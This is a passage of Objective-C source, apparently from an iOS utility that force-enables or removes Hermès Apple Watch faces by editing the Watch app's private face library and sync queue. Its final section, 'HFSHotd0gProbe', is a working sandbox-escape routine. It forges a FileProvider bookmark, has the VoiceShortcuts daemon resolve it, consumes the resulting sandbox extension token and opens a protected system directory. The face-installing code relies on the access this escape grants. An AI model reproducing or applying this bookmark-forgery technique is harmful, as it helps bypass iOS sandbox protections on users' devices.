            } else if (![[NSFileManager defaultManager] fileExistsAtPath:fjsonPath]) {
                mkdir(fdir.fileSystemRepresentation, 0755);
                HFSWriteFile(fjsonPath, [f[@"json"] dataUsingEncoding:NSUTF8StringEncoding]);
            }
        }

        BOOL legacyTarget = targetUUID.length && !HFSIsHermesFaceUUID(targetUUID) && ([HFSStyleForUUID(manifest, targetUUID) integerValue] != 44);
        BOOL selectionChange = targetUUID.length && (![curSelected isEqualToString:targetUUID] || legacyTarget);
        BOOL changed = (added.count > 0) || selectionChange;
        if (!changed) {
            if (seq <= statusSeq) {
                HFSLog(@"already enabled and synced (seq=%ld statusSeq=%ld)", seq, statusSeq);
            return @"Hermès faces are already in your collection. Open the Watch app to see them under My Faces.";
            }
            return @"Your Apple Watch hasn’t synced yet. Restart your iPhone, then open the Watch app with your Apple Watch nearby and unlocked.";
        }

        seq += 1;
        gHFSFacesDidChange = YES;
        NSString *seqStr = [NSString stringWithFormat:@"%ld", seq];
        if (manifestDirty) {
            NSData *nm = [NSPropertyListSerialization dataWithPropertyList:manifest format:NSPropertyListXMLFormat_v1_0 options:0 error:nil];
            HFSWriteFile(manifestPath, nm);
        }
        HFSWriteFile(seqPath, [seqStr dataUsingEncoding:NSUTF8StringEncoding]);
        if (selectionChange) {
            HFSWriteFile([libBase stringByAppendingPathComponent:@"selected-uuid.string"], [targetUUID dataUsingEncoding:NSUTF8StringEncoding]);
            HFSWriteFile([libBase stringByAppendingPathComponent:@"selected-uuid-sequence-id.string"], [seqStr dataUsingEncoding:NSUTF8StringEncoding]);
        }

        NSString *outgoingPath = [syncDir stringByAppendingPathComponent:@"outgoing-messages.plist"];
        NSMutableArray<NSDictionary *> *msgs = [NSMutableArray array];
        NSData *oldOut = [NSData dataWithContentsOfFile:outgoingPath];
        if (oldOut.length) {
            id old = [NSPropertyListSerialization propertyListWithData:oldOut options:NSPropertyListMutableContainers format:NULL error:nil];
            if ([old isKindOfClass:[NSArray class]]) [msgs addObjectsFromArray:old];
        }
        NSUInteger preexisting = msgs.count;
        NSMutableArray<NSString *> *problems = [NSMutableArray array];
        for (NSDictionary *f in added) {
            NSData *zip = HFSZipFaceJSON(f[@"json"]);
            if (!zip.length) { [problems addObject:@"AddFace payload zip failed"]; continue; }
            NSString *pid = [[NSUUID UUID] UUIDString];
            if (!HFSWriteFile([msgPayloads stringByAppendingPathComponent:[pid stringByAppendingPathExtension:@"data"]], zip)) {
                [problems addObject:@"AddFace payload write failed"];
            }
            [msgs addObject:@{@"message-type": @0, @"face-uuid": f[@"uuid"], @"payload-id": pid}];
        }
        if (selectionChange) {
            NSData *selData = HFSSelectFacePayload(targetUUID);
            if (selData.length) {
                NSString *spid = [[NSUUID UUID] UUIDString];
                if (!HFSWriteFile([msgPayloads stringByAppendingPathComponent:[spid stringByAppendingPathExtension:@"data"]], selData)) {
                    [problems addObject:@"SelectFace payload write failed"];
                }
                [msgs addObject:@{@"message-type": @4, @"payload-id": spid}];
            } else {
                [problems addObject:@"invalid selected UUID"];
            }
        }
        NSData *outData = [NSPropertyListSerialization dataWithPropertyList:msgs format:NSPropertyListXMLFormat_v1_0 options:0 error:nil];
        BOOL ow = HFSWriteFile(outgoingPath, outData);
        if (!ow) [problems addObject:@"outgoing queue write failed"];
        HFSLog(@"added=%lu seq=%ld selected=%@ selectionChange=%d newMsgs=%lu totalMsgs=%lu outgoingWrite=%d problems=%@",
               (unsigned long)added.count, seq, targetUUID, selectionChange, (unsigned long)(msgs.count - preexisting), (unsigned long)msgs.count, ow, problems);

        if (problems.count) return @"Some changes may be incomplete. Open the Watch app to check My Faces. If your watch stops responding, choose another face from your iPhone.";
        return @"Your Hermès faces are ready to sync. Restart your iPhone, then open the Watch app with your Apple Watch nearby and unlocked.";
    }
}

const char *HFSEnableAllHermesFacesUTF8(void) {
    NSString *result = HFSEnableAllHermesFacesImpl();
    HFSLog(@"result: %@", result);
    return strdup(result.UTF8String ?: "Unknown error");
}

#pragma mark - Disable forced Hermès faces

static BOOL HFSManifestHasUUID(NSArray *manifest, NSString *uuid) {
    if (!uuid.length) return NO;
    for (id entry in manifest) {
        if ([entry isKindOfClass:[NSDictionary class]] && [entry[@"uuid"] isEqual:uuid]) return YES;
    }
    return NO;
}

// Return YES when a queued sync message would install or select one of the
// forced Hermès faces. SelectFace payloads are the raw UTF-8 UUID of the target.
static BOOL HFSMessageTargetsHermesFace(NSDictionary *message, NSString *msgPayloads) {
    if (![message isKindOfClass:[NSDictionary class]]) return NO;
    NSNumber *type = message[@"message-type"];
    // RemoveFace (3) messages target the Hermès UUIDs but must be kept: they
    // are what removes the crash-prone faces from the watch library.
    if ([type integerValue] == 3) return NO;
    if (HFSIsHermesFaceUUID(message[@"face-uuid"])) return YES;
    if ([type integerValue] == 4) {
        NSString *pid = message[@"payload-id"];
        if (![pid isKindOfClass:[NSString class]] || !pid.length) return NO;
        NSString *path = [msgPayloads stringByAppendingPathComponent:[pid stringByAppendingPathExtension:@"data"]];
        NSData *data = [NSData dataWithContentsOfFile:path];
        if (!data.length) return NO;
        NSString *uuid = [[NSString alloc] initWithData:data encoding:NSUTF8StringEncoding];
        uuid = [uuid stringByTrimmingCharactersInSet:[NSCharacterSet whitespaceAndNewlineCharacterSet]];
        return HFSIsHermesFaceUUID(uuid);
    }
    return NO;
}

static NSString *HFSDisableAllHermesFacesImpl(void) {
    @autoreleasepool {
        gHFSFacesDidChange = NO;
        HFSLog(@"=== disable forced Hermès faces ===");
        NSString *connectErr = nil;
        if (!HFSConnect(&connectErr)) {
            return connectErr ?: @"Could not connect to the system bookmark service.";
        }
        NSString *perDeviceStores = [kHFSRoot stringByAppendingPathComponent:@"CollectionStores/PerDeviceStores"];
        if (!HFSGrantPath(perDeviceStores)) {
            return @"We couldn’t load your watch faces. Make sure your Apple Watch is paired, then open the Watch app on your iPhone and try again.";
        }
        NSString *watchUUID = HFSFindWatchUUID(perDeviceStores);
        if (!watchUUID) {
            return @"We couldn’t load your watch faces. Make sure your Apple Watch is paired, then open the Watch app on your iPhone and try again.";
        }
        NSString *libBase = [[perDeviceStores stringByAppendingPathComponent:watchUUID] stringByAppendingPathComponent:@"LibraryFaces"];
        NSString *syncDir = [[kHFSRoot stringByAppendingPathComponent:@"Sync"] stringByAppendingPathComponent:watchUUID];
        NSString *msgPayloads = [[kHFSRoot stringByAppendingPathComponent:@"Sync"] stringByAppendingPathComponent:@"MessagePayloads"];
        BOOL gLib = HFSGrantPath(libBase);
        BOOL gSync = HFSGrantPath(syncDir);
        BOOL gPayloads = HFSGrantPath(msgPayloads);
        HFSLog(@"watchUUID=%@ lib=%d sync=%d payloads=%d", watchUUID, gLib, gSync, gPayloads);
        if (!gLib || !gSync || !gPayloads) {
            return @"We couldn’t load your watch faces. Make sure your Apple Watch is paired, then open the Watch app on your iPhone and try again.";
        }

        NSString *manifestPath = [libBase stringByAppendingPathComponent:@"manifest.plist"];
        NSData *md = [NSData dataWithContentsOfFile:manifestPath];
        NSMutableArray *manifest = md.length ? [[NSPropertyListSerialization propertyListWithData:md options:NSPropertyListMutableContainers format:NULL error:nil] mutableCopy] : nil;
        if (![manifest isKindOfClass:[NSMutableArray class]]) {
            HFSLog(@"manifest read failed path=%@ errno=%d", manifestPath, errno);
            return @"We couldn’t load your watch faces. Make sure your Apple Watch is paired, then open the Watch app on your iPhone and try again.";
        }
        NSString *seqPath = [libBase stringByAppendingPathComponent:@"sequence-id.string"];
        long seq = [[NSString stringWithContentsOfFile:seqPath encoding:NSUTF8StringEncoding error:nil] longLongValue];
        if (seq <= 0) seq = 1;
        NSString *selectedPath = [libBase stringByAppendingPathComponent:@"selected-uuid.string"];
        NSString *curSelected = [NSString stringWithContentsOfFile:selectedPath encoding:NSUTF8StringEncoding error:nil];
        HFSLog(@"manifest=%lu seq=%ld selected=%@", (unsigned long)manifest.count, seq, curSelected);

        NSMutableArray *kept = [NSMutableArray array];
        NSMutableArray<NSString *> *removedUUIDs = [NSMutableArray array];
        for (id entry in manifest) {
            if ([entry isKindOfClass:[NSDictionary class]] && HFSIsHermesFaceUUID(entry[@"uuid"])) {
                NSString *uuid = entry[@"uuid"];
                if (![removedUUIDs containsObject:uuid]) [removedUUIDs addObject:uuid];
            } else {
                [kept addObject:entry];
            }
        }

        NSUserDefaults *defs = [NSUserDefaults standardUserDefaults];
        NSString *saved = [defs stringForKey:kHFSLastNonHermesUUIDKey];
        NSString *safeUUID = nil;
        if (saved.length && !HFSIsHermesFaceUUID(saved) && HFSManifestHasUUID(kept, saved) && [HFSStyleForUUID(kept, saved) integerValue] != 44) {
            safeUUID = saved;
        } else if (curSelected.length && !HFSIsHermesFaceUUID(curSelected) && HFSManifestHasUUID(kept, curSelected) && [HFSStyleForUUID(kept, curSelected) integerValue] != 44) {
            safeUUID = curSelected;
        } else {
            for (id entry in kept) {
                if ([entry isKindOfClass:[NSDictionary class]] &&
                    [entry[@"uuid"] isKindOfClass:[NSString class]] &&
                    !HFSIsHermesFaceUUID(entry[@"uuid"]) && [entry[@"style"] integerValue] != 44) {
                    safeUUID = entry[@"uuid"];
                    break;
                }
            }
        }
        BOOL selectionChange = safeUUID.length && ![curSelected isEqualToString:safeUUID];
        BOOL forceSelect = safeUUID.length > 0;
        BOOL changed = removedUUIDs.count > 0 || selectionChange || forceSelect;
        if (!changed) {
            HFSLog(@"nothing to disable (removed=0 selected=%@)", curSelected);
            return @"There are no Hermès faces to remove from this iPhone. If your watch still shows one, choose another face in the Watch app.";
        }

        NSFileManager *fm = [NSFileManager defaultManager];
        NSString *facesDir = [libBase stringByAppendingPathComponent:@"Faces"];
        for (NSString *uuid in removedUUIDs) {
            NSString *faceDir = [facesDir stringByAppendingPathComponent:uuid];
            if ([fm fileExistsAtPath:faceDir]) {
                NSError *removeErr = nil;
                if ([fm removeItemAtPath:faceDir error:&removeErr]) {
                    HFSLog(@"removed face dir %@", uuid);
                } else {
                    HFSLog(@"remove face dir %@ failed: %@", uuid, removeErr);
                }
            }
        }

        NSMutableArray<NSString *> *problems = [NSMutableArray array];
        NSString *outgoingPath = [syncDir stringByAppendingPathComponent:@"outgoing-messages.plist"];
        NSMutableArray<NSDictionary *> *msgs = [NSMutableArray array];
        NSData *oldOut = [NSData dataWithContentsOfFile:outgoingPath];
        NSUInteger dropped = 0;
        if (oldOut.length) {
            id old = [NSPropertyListSerialization propertyListWithData:oldOut options:NSPropertyListMutableContainers format:NULL error:nil];
            if ([old isKindOfClass:[NSArray class]]) {
                for (id message in (NSArray *)old) {
                    if (HFSMessageTargetsHermesFace(message, msgPayloads)) {
                        dropped += 1;
                        HFSLog(@"dropped queued Hermès message: %@", message);
                        continue;
                    }
                    if ([message isKindOfClass:[NSDictionary class]]) [msgs addObject:message];
                }
            }
        }

        NSUInteger queuedSelect = 0;
        if (safeUUID.length) {
            NSData *selData = HFSSelectFacePayload(safeUUID);
            if (selData.length) {
                NSString *spid = [[NSUUID UUID] UUIDString];
                if (!HFSWriteFile([msgPayloads stringByAppendingPathComponent:[spid stringByAppendingPathExtension:@"data"]], selData)) {
                    [problems addObject:@"SelectFace payload write failed"];
                } else {
                    [msgs addObject:@{@"message-type": @4, @"payload-id": spid}];
                    queuedSelect = 1;
                }
            } else {
                [problems addObject:@"invalid safe face UUID"];
            }
        } else {
            [problems addObject:@"no non-Hermès face found to select"];
        }

        NSMutableArray<NSString *> *removeUUIDs = [removedUUIDs mutableCopy];
        for (NSString *uuid in @[kHFSHermes2025UUID, kHFSHermes2026UUID]) {
            if (![removeUUIDs containsObject:uuid]) [removeUUIDs addObject:uuid];
        }
        NSUInteger queuedRemove = 0;
        for (NSString *uuid in removeUUIDs) {
            [msgs addObject:@{@"message-type": @3, @"face-uuid": uuid}];
            queuedRemove += 1;
        }

        seq += 1;
        gHFSFacesDidChange = YES;
        NSString *seqStr = [NSString stringWithFormat:@"%ld", seq];
        NSData *nm = [NSPropertyListSerialization dataWithPropertyList:kept format:NSPropertyListXMLFormat_v1_0 options:0 error:nil];
        if (!HFSWriteFile(manifestPath, nm)) [problems addObject:@"manifest write failed"];
        HFSWriteFile(seqPath, [seqStr dataUsingEncoding:NSUTF8StringEncoding]);
        if (safeUUID.length) {
            if (!HFSWriteFile(selectedPath, [safeUUID dataUsingEncoding:NSUTF8StringEncoding])) {
                [problems addObject:@"selected-uuid write failed"];
            }
            HFSWriteFile([libBase stringByAppendingPathComponent:@"selected-uuid-sequence-id.string"], [seqStr dataUsingEncoding:NSUTF8StringEncoding]);
        }
        NSData *outData = [NSPropertyListSerialization dataWithPropertyList:msgs format:NSPropertyListXMLFormat_v1_0 options:0 error:nil];
        BOOL ow = HFSWriteFile(outgoingPath, outData);
        if (!ow) [problems addObject:@"outgoing queue write failed"];
        HFSLog(@"removed=%lu droppedMsgs=%lu seq=%ld selected=%@ queuedSelect=%lu queuedRemove=%lu totalMsgs=%lu outgoingWrite=%d problems=%@",
               (unsigned long)removedUUIDs.count, (unsigned long)dropped, seq, safeUUID,
               (unsigned long)queuedSelect, (unsigned long)queuedRemove, (unsigned long)msgs.count, ow, problems);

        if (problems.count) return @"Some changes may be incomplete. Open the Watch app to check My Faces. If your watch stops responding, choose another face from your iPhone.";
        return @"Your changes are ready to sync. Restart your iPhone, then open the Watch app with your Apple Watch nearby and unlocked. If a Hermès face still appears, choose another face in the Watch app.";
    }
}

const char *HFSDisableAllHermesFacesUTF8(void) {
    NSString *result = HFSDisableAllHermesFacesImpl();
    HFSLog(@"result: %@", result);
    return strdup(result.UTF8String ?: "Unknown error");
}

#pragma mark - hotd0g vulnerability probe

static int gHFSProbeResult = -1;
static NSString *gHFSProbeReport = nil;
static int64_t (*gHFSReleaseHandle)(int64_t) = NULL;

// Runtime test of the actual hotd0g primitive rather than an OS-version guess:
// connect to VoiceShortcuts, forge a LocalStorage fid= bookmark for a path the
// app cannot normally open, resolve it through the daemon, consume the returned
// scope, verify the directory opens, then release the probe token.
int HFSHotd0gProbe(void) {
    @autoreleasepool {
        HFSLog(@"=== hotd0g vulnerability probe ===");
        void (^fail)(NSString *) = ^(NSString *reason) {
            gHFSProbeResult = 0;
            gHFSProbeReport = [reason copy];
            HFSLog(@"probe unavailable: %@", reason);
        };
        NSString *connectErr = nil;
        if (!HFSConnect(&connectErr)) {
            fail(connectErr ?: @"Could not connect to the VoiceShortcuts bookmark service.");
            return 0;
        }
        if (!gHFSBlob.length || !gHFSCarrierBookmark.length) {
            fail(@"No FileProvider carrier bookmark is available.");
            return 0;
        }

        NSString *testPath = @"/private/var/mobile/Library";
        struct stat st = {0};
        if (lstat(testPath.fileSystemRepresentation, &st) != 0) {
            fail(@"The hotd0g test path is not reachable on this device.");
            return 0;
        }
        NSString *fpid = [NSString stringWithFormat:
            @"fp:/%@/com.apple.FileProvider.LocalStorage//fid=%llu",
            gHFSBlob, (unsigned long long)st.st_ino];
        NSData *forged = HFSBRebuild(gHFSCarrierBookmark, 0x2070,
            [fpid dataUsingEncoding:NSUTF8StringEncoding], 0x0101);
        if (!forged) {
            fail(@"Could not build the forged bookmark.");
            return 0;
        }
        NSString *resolved = nil;
        NSString *resolveErr = nil;
        NSData *scope = HFSResolveBookmark(forged, &resolved, &resolveErr);
        if (!scope.length) {
            fail([NSString stringWithFormat:@"Forged bookmark was rejected (%@).",
                  resolveErr ?: @"no scope token"]);
            return 0;
        }
        if (!gHFSConsume) {
            fail(@"sandbox_extension_consume is unavailable.");
            return 0;
        }
        NSMutableData *z = [scope mutableCopy];
        char nul = 0;
        [z appendBytes:&nul length:1];
        int64_t handle = gHFSConsume((const char *)z.bytes);
        if (handle < 0) {
            fail(@"sandbox_extension_consume rejected the returned token.");
            return 0;
        }
        if (!gHFSReleaseHandle) {
            gHFSReleaseHandle = (int64_t (*)(int64_t))dlsym(RTLD_DEFAULT, "sandbox_extension_release");
        }
        DIR *dir = opendir(testPath.fileSystemRepresentation);
        BOOL accessible = dir != NULL;
        if (dir) closedir(dir);
        if (gHFSReleaseHandle) gHFSReleaseHandle(handle);
        if (accessible) {
            gHFSProbeResult = 1;
            gHFSProbeReport = [NSString stringWithFormat:
                @"hotd0g forged-bookmark test succeeded (%@).", resolved ?: testPath];
            HFSLog(@"probe available: %@", gHFSProbeReport);
            return 1;
        }
        fail(@"A scope was returned, but the test directory could not be opened.");
        return 0;
    }
}

const char *HFSHotd0gProbeReport(void) {
    return gHFSProbeReport.UTF8String ?: "";
}
